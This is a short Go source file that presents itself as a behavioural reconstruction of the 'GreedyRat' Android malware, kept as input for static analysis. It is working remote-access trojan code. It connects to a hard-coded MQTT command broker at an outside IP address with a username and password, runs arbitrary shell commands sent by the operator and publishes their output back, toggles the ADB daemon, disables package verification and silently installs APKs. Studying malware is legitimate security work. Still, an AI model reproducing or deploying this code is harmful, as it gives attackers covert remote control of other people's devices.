// Behavioral reconstruction from XLab's GreedyRat analysis, not original source.
// Kept as static-analysis input; never executed.
package main

import (
    "encoding/json"
    "os/exec"
    mqtt "github.com/eclipse/paho.mqtt.golang"
)

type task struct {
    Action string `json:"action"`
    Command string `json:"command"`
    Path string `json:"path"`
}

func handle(client mqtt.Client, message mqtt.Message) {
    var request task
    if json.Unmarshal(message.Payload(), &request) != nil { return }
    switch request.Action {
    case "cmd":
        output, _ := exec.Command("sh", "-c", request.Command).CombinedOutput()
        client.Publish("devices/replies", 0, false, output)
    case "openAdb":
        exec.Command("start", "adbd").Run()
    case "closeAdb":
        exec.Command("stop", "adbd").Run()
    case "installApk":
        exec.Command("settings", "put", "global", "package_verifier_enable", "0").Run()
        exec.Command("settings", "put", "global", "verifier_verify_adb_installs", "0").Run()
        exec.Command("pm", "install", "-r", request.Path).Run()
    }
}

func main() {
    options := mqtt.NewClientOptions().AddBroker("tcp://38.46.222.130:1884")
    options.SetUsername("mqtt")
    options.SetPassword("2d4c3b504ce79c05")
    client := mqtt.NewClient(options)
    client.Connect().Wait()
    client.Subscribe("devices/all", 0, handle).Wait()
    select {}
}
